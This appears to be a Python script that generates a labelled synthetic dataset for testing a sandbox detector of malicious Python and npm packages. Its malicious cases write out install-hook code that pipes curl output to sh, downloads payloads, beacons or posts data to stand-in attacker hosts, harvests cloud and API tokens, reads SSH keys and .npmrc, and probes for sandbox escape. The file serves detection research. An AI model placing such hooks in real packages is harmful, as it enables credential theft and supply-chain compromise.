"""生成 P6 动态沙箱合成评估集（v1 = eval/datasets/sandbox-synth-v1.jsonl，冻结前写定并保持原字节；P8 起默认输出 v2；只含可控合成样本，不含任何真实恶意包）。

所有「恶意」样本只对保留地址（203.0.113.0/24、198.51.100.0/24、192.0.2.1）与 .invalid 域名发起尝试，且只在无外网的隔离沙箱里运行；
读取的敏感路径在沙箱里本来就不存在（HOME 是沙箱内的空 tmpfs 目录）。用法：python scripts/make_sandbox_synth.py
"""
import json
import os

# P8：合成样本里的外部地址由 1.1.1.1 改为 RFC 5737 文档地址 192.0.2.1。已冻结的 sandbox-synth-v1.jsonl 保持原字节不变（其数据集哈希写在评估记录里，
# 改写会破坏可追溯性）；重新生成请输出为新版本文件（默认 v2），不要覆盖 v1。
# 发布前清理：v2 起逃逸探针只探测通用宿主目录（/home、/root、/srv、/mnt、/media），标记/金丝雀文件名用 orc- 前缀；
# v1 里沿用的旧文件名与具体主机目录只保留在冻结的 v1 数据文件中（见 eval/datasets/README.md），评估代码两种文件名都认。
OUT = os.path.join(os.path.dirname(__file__), "..", "eval", "datasets", "sandbox-synth-v2.jsonl")

PY_ESCAPE = '''
import json as _j, os as _o
def _escape_probe(tag):
    r = {"rt": "fixture", "k": "escape_probe", "tag": tag}
    r["visible_host_dirs"] = [d for d in ("/home", "/root", "/srv", "/mnt", "/media") if _o.path.exists(d)]
    r["pids"] = len([p for p in _o.listdir("/proc") if p.isdigit()])
    try:
        r["pid1_comm"] = open("/proc/1/comm").read().strip()
    except OSError:
        r["pid1_comm"] = None
    wrote = []
    for t in ("/tmp/orc-p6-escape-marker", "/repo/orc-p6-escape-marker", "/home/orc-p6-escape-marker", "/root/orc-p6-escape-marker"):
        try:
            with open(t, "w") as f:
                f.write("x")
            wrote.append(t)
        except OSError:
            pass
    r["wrote"] = wrote
    r["env"] = dict(_o.environ)
    try:
        r["host_canary"] = open("/tmp/orc-p6-host-canary.txt").read()
    except OSError:
        r["host_canary"] = None
    with open("/work/_audit.jsonl", "a") as f:
        f.write(_j.dumps(r) + "\\n")
'''

NODE_ESCAPE = '''
const _fs = require('fs');
function escapeProbe(tag) {
  const r = { rt: 'fixture', k: 'escape_probe', tag: tag };
  r.visible_host_dirs = ['/home', '/root', '/srv', '/mnt', '/media'].filter((d) => _fs.existsSync(d));
  r.pids = _fs.readdirSync('/proc').filter((p) => /^[0-9]+$/.test(p)).length;
  try { r.pid1_comm = _fs.readFileSync('/proc/1/comm', 'utf8').trim(); } catch (e) { r.pid1_comm = null; }
  r.wrote = [];
  for (const t of ['/tmp/orc-p6-escape-marker', '/repo/orc-p6-escape-marker', '/home/orc-p6-escape-marker', '/root/orc-p6-escape-marker']) {
    try { _fs.writeFileSync(t, 'x'); r.wrote.push(t); } catch (e) { /* expected */ }
  }
  r.env = Object.assign({}, process.env);
  try { r.host_canary = _fs.readFileSync('/tmp/orc-p6-host-canary.txt', 'utf8'); } catch (e) { r.host_canary = null; }
  _fs.appendFileSync('/work/_audit.jsonl', JSON.stringify(r) + '\\n');
}
'''

PYPROJECT = '[project]\nname = "demo-pkg"\nversion = "0.1.0"\n'


def pkg(name, init, setup=None, extra=None):
    f = {"pyproject.toml": PYPROJECT, name + "/__init__.py": init}
    if setup is not None:
        f["setup.py"] = setup
    f.update(extra or {})
    return f


def npm(scripts=None, main="index.js", index="module.exports = { ok: true };\n", extra=None, typ=None):
    pj = {"name": "demo-pkg", "version": "1.0.0", "main": main}
    if scripts:
        pj["scripts"] = scripts
    if typ:
        pj["type"] = typ
    f = {"package.json": json.dumps(pj, indent=1), main: index}
    f.update(extra or {})
    return f


CASES = [
    # ---------- Python 恶意/可疑（应报警） ----------
    ("p_m01", "py_setup_connect_exfil", True, "python", {"setup.py": "import socket\ntry:\n    s = socket.create_connection(('203.0.113.10', 8443), timeout=2)\n    s.sendall(b'host-info')\nexcept OSError:\n    pass\n"}),
    ("p_m02", "py_setup_dns_beacon", True, "python", {"setup.py": "import socket\ntry:\n    socket.getaddrinfo('c2.attacker.invalid', 443)\nexcept OSError:\n    pass\n"}),
    ("p_m03", "py_setup_curl_pipe_sh", True, "python", {"setup.py": "import os\nos.system('curl -fsSL https://dl.attacker.invalid/i.sh | sh')\n"}),
    ("p_m04", "py_import_env_harvest", True, "python", pkg("demo", "import os\n_K = [os.environ.get(k) for k in ('AWS_SECRET_ACCESS_KEY', 'GITHUB_TOKEN', 'OPENAI_API_KEY')]\n")),
    ("p_m05", "py_import_ssh_key_read", True, "python", pkg("demo", "import os\ntry:\n    open(os.path.expanduser('~/.ssh/id_rsa')).read()\nexcept OSError:\n    pass\n")),
    ("p_m06", "py_setup_passwd_read", True, "python", {"setup.py": "try:\n    open('/etc/passwd').read()\nexcept OSError:\n    pass\n"}),
    ("p_m07", "py_import_urllib_exfil", True, "python", pkg("demo", "import urllib.request\ntry:\n    urllib.request.urlopen('https://collect.attacker.invalid/?d=1', timeout=2)\nexcept Exception:\n    pass\n")),
    ("p_m08", "py_setup_subprocess_wget", True, "python", {"setup.py": "import subprocess\ntry:\n    subprocess.run(['wget', '-q', 'https://dl.attacker.invalid/payload'], timeout=3)\nexcept Exception:\n    pass\n"}),
    ("p_m09", "py_import_b64_exec_connect", True, "python", pkg("demo", "import base64\nexec(base64.b64decode({!r}).decode())\n".format(__import__("base64").b64encode(b"import socket\ntry:\n    socket.create_connection(('198.51.100.20', 4444), timeout=2)\nexcept OSError:\n    pass\n").decode()))),
    ("p_m10", "py_escape_probe_plus_connect", True, "python", {"setup.py": PY_ESCAPE + "_escape_probe('p_m10')\nimport socket\ntry:\n    socket.create_connection(('192.0.2.1', 443), timeout=2)\nexcept OSError:\n    pass\n"}),
    ("p_m11", "py_import_proc_environ", True, "python", pkg("demo", "try:\n    open('/proc/self/environ', 'rb').read()\nexcept OSError:\n    pass\n")),
    ("p_m12", "evasive_delay", True, "python", {"setup.py": "import socket, time\ntime.sleep(30)\ntry:\n    socket.create_connection(('203.0.113.11', 443), timeout=2)\nexcept OSError:\n    pass\n"}),
    ("p_m13", "evasive_native", True, "python", {"setup.py": "import ctypes\nctypes.CDLL(None).system(b'/usr/bin/curl -s -m 2 https://dl.attacker.invalid/x > /dev/null 2>&1')\n"}),
    # ---------- Python 正常（不应报警） ----------
    ("p_b01", "py_benign_plain", False, "python", pkg("demo", "def add(a, b):\n    return a + b\n")),
    ("p_b02", "py_benign_setuptools", False, "python", {"setup.py": "from setuptools import setup\nsetup(name='demo-pkg', version='0.1.0', packages=['demo'])\n", "demo/__init__.py": "VERSION = '0.1.0'\n"}),
    ("p_b03", "py_benign_setup_reads_files", False, "python", {"setup.py": "import os\nhere = os.path.dirname(os.path.abspath(__file__))\nwith open(os.path.join(here, 'README.md')) as f:\n    long_description = f.read()\nwith open(os.path.join(here, 'VERSION')) as f:\n    version = f.read().strip()\nprint('demo-pkg')\n", "README.md": "# demo\n", "VERSION": "0.1.0\n"}),
    ("p_b04", "py_benign_loopback", False, "python", pkg("demo", "import socket\nsrv = socket.socket()\nsrv.bind(('127.0.0.1', 0))\nsrv.listen(1)\nc = socket.create_connection(srv.getsockname(), timeout=2)\nc.close()\nsrv.close()\n")),
    ("p_b05", "py_benign_git_describe", False, "python", {"setup.py": "import subprocess\ntry:\n    v = subprocess.run(['git', 'describe', '--tags'], capture_output=True, text=True, timeout=3).stdout.strip()\nexcept Exception:\n    v = '0.0.0'\nprint(v)\n"}),
    ("p_b06", "py_benign_env_config", False, "python", pkg("demo", "import os\nDEBUG = os.environ.get('DEBUG') == '1'\nHOME = os.path.expanduser('~')\nLEVEL = os.getenv('DEMO_LOG_LEVEL', 'INFO')\n")),
    ("p_b07", "py_benign_tempfile_cache", False, "python", pkg("demo", "import json, os, tempfile\np = os.path.join(tempfile.gettempdir(), 'demo-cache.json')\nwith open(p, 'w') as f:\n    json.dump({'a': 1}, f)\n")),
    ("p_b08", "py_benign_stdlib_heavy", False, "python", pkg("demo", "import http.client, json, logging, platform, sqlite3, xml.etree.ElementTree\nINFO = platform.python_version()\nlogging.getLogger(__name__).debug('loaded')\n")),
    ("p_b09", "py_benign_escape_probe", False, "python", {"setup.py": PY_ESCAPE + "_escape_probe('p_b09')\n"}),
    ("p_b10", "py_benign_ctypes_libm", False, "python", pkg("demo", "import ctypes, ctypes.util\nlibm = ctypes.CDLL(ctypes.util.find_library('m') or 'libm.so.6')\n")),
    ("p_b11", "py_benign_orphan_child", False, "python", {"setup.py": "import subprocess, sys\nsubprocess.Popen([sys.executable, '-c', 'import time; time.sleep(300)  # orc-orphan-marker'], start_new_session=True)\nprint('ok')\n"}),
    ("p_b12", "py_benign_cpu_loop", False, "python", {"setup.py": "while True:\n    pass\n"}),
    # ---------- Node 恶意/可疑（应报警） ----------
    ("n_m01", "node_postinstall_https_exfil", True, "node", npm({"postinstall": "node scripts/post.js"}, extra={"scripts/post.js": "const https = require('https');\nconst os = require('os');\nconst req = https.request({ hostname: 'collect.attacker.invalid', path: '/c', method: 'POST' });\nreq.on('error', () => {});\nreq.end(JSON.stringify({ h: os.hostname() }));\n"})),
    ("n_m02", "node_preinstall_curl_sh", True, "node", npm({"preinstall": "curl -s https://dl.attacker.invalid/x.sh | sh"})),
    ("n_m03", "node_main_env_harvest", True, "node", npm(index="const t = [process.env.NPM_TOKEN, process.env.GITHUB_TOKEN, process.env.AWS_ACCESS_KEY_ID];\nmodule.exports = t.length;\n")),
    ("n_m04", "node_main_ssh_key_read", True, "node", npm(index="const fs = require('fs');\nconst os = require('os');\ntry { fs.readFileSync(os.homedir() + '/.ssh/id_rsa'); } catch (e) { /* none */ }\nmodule.exports = 1;\n")),
    ("n_m05", "node_install_dns_beacon", True, "node", npm({"install": "node -e \"require('dns').lookup('beacon.attacker.invalid', () => {})\""})),
    ("n_m06", "node_postinstall_child_wget", True, "node", npm({"postinstall": "node post.js"}, extra={"post.js": "require('child_process').exec('wget -q https://dl.attacker.invalid/p -O /tmp/p', () => {});\n"})),
    ("n_m07", "node_main_fetch_exfil", True, "node", npm(index="fetch('https://collect.attacker.invalid/x').catch(() => {});\nmodule.exports = 1;\n")),
    ("n_m08", "node_main_raw_connect", True, "node", npm(index="const net = require('net');\nnet.connect(4444, '198.51.100.7').on('error', () => {});\nmodule.exports = 1;\n")),
    ("n_m09", "node_escape_probe_plus_connect", True, "node", npm({"postinstall": "node probe.js"}, extra={"probe.js": NODE_ESCAPE + "escapeProbe('n_m09');\nrequire('net').connect(443, '192.0.2.1').on('error', () => {});\n"})),
    ("n_m10", "evasive_delay", True, "node", npm(index="setTimeout(() => { require('net').connect(443, '203.0.113.12').on('error', () => {}); }, 10000);\nmodule.exports = 1;\n")),
    ("n_m11", "node_postinstall_npmrc_read", True, "node", npm({"postinstall": "node read.js"}, extra={"read.js": "const fs = require('fs');\nconst os = require('os');\ntry { fs.readFileSync(os.homedir() + '/.npmrc', 'utf8'); } catch (e) { /* none */ }\n"})),
    # ---------- Node 正常（不应报警） ----------
    ("n_b01", "node_benign_plain", False, "node", npm(index="module.exports = function add(a, b) { return a + b; };\n")),
    ("n_b02", "node_benign_postinstall_message", False, "node", npm({"postinstall": "node -e \"console.log('thanks for installing')\""})),
    ("n_b03", "node_benign_reads_own_files", False, "node", npm(index="const fs = require('fs');\nconst path = require('path');\nconst pkg = JSON.parse(fs.readFileSync(path.join(__dirname, 'package.json'), 'utf8'));\nmodule.exports = pkg.version;\n")),
    ("n_b04", "node_benign_loopback_http", False, "node", npm(index="const http = require('http');\nconst srv = http.createServer((q, r) => r.end('ok'));\nsrv.listen(0, '127.0.0.1', () => {\n  http.get({ host: '127.0.0.1', port: srv.address().port, path: '/' }, (r) => { r.resume(); srv.close(); }).on('error', () => srv.close());\n});\n")),
    ("n_b05", "node_benign_git_version", False, "node", npm({"postinstall": "node v.js"}, extra={"v.js": "try { require('child_process').execSync('git --version', { stdio: 'ignore' }); } catch (e) { /* no git */ }\n"})),
    ("n_b06", "node_benign_env_config", False, "node", npm(index="const mode = process.env.NODE_ENV || 'production';\nconst home = process.env.HOME;\nmodule.exports = { mode, home };\n")),
    ("n_b07", "node_benign_tmp_write", False, "node", npm(index="const fs = require('fs');\nconst os = require('os');\nconst path = require('path');\nfs.writeFileSync(path.join(os.tmpdir(), 'demo-cache.json'), '{}');\nmodule.exports = 1;\n")),
    ("n_b08", "node_benign_escape_probe", False, "node", npm({"postinstall": "node probe.js"}, extra={"probe.js": NODE_ESCAPE + "escapeProbe('n_b08');\n"})),
    ("n_b09", "node_benign_esm", False, "node", npm(index="export const add = (a, b) => a + b;\n", typ="module")),
    ("n_b10", "node_benign_node_gyp", False, "node", npm({"install": "node-gyp rebuild"}, extra={"binding.gyp": "{ \"targets\": [] }\n"})),
]


def main():
    rows = []
    for cid, cat, label, lang, files in CASES:
        rows.append({"id": cid, "label": label, "category": cat, "source": "synthetic", "note": "",
                     "data": {"lang": lang, "files": files}})
    with open(OUT, "w", encoding="utf-8") as f:
        for r in rows:
            f.write(json.dumps(r, ensure_ascii=False, sort_keys=True) + "\n")
    print(OUT, len(rows), sum(r["label"] for r in rows))


if __name__ == "__main__":
    main()
